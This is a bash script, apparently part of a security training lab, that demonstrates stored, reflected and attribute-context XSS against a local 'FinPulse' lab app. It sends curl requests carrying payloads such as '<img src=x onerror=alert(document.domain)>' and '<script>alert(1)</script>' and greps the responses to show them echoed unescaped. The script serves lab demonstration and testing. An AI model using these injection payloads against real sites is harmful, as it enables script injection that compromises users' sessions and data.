#!/usr/bin/env bash
# S6 – stored, reflected and attribute XSS (HTTP view)
# ⚖️ Doar pe medii autorizate – rulează numai împotriva laboratorului FinPulse local.
set -u
source "$(dirname "$0")/../_lib.sh"
lab_reset
ALICE=$(login "$ALICE_EMAIL" "$ALICE_PW")
show curl -s -X POST "$BASE/api/v1/reports/1043401/comments" -H "Authorization: Bearer $ALICE" -H 'Content-Type: application/json' -d '{"body":"Verificat <img src=x onerror=alert(document.domain)> <b>ok</b>"}'
show curl -s "$BASE/api/v1/reports/1043401/comments" -H "Authorization: Bearer $ALICE"
echo "# reflected XSS – the relevant line of /search:"
curl -s -G "$BASE/search" --data-urlencode 'q=<script>alert(1)</script>' | grep -i 'Rezultate pentru'
curl -s -X PATCH "$BASE/api/v1/profile" -H "Authorization: Bearer $ALICE" -H 'Content-Type: application/json' -d '{"displayName":"\"><img src=x onerror=alert(1)>"}' > /dev/null
echo "# attribute context – the displayName input of /profile:"
curl -s "$BASE/profile" -H "Authorization: Bearer $ALICE" | grep -i 'id="displayName"'
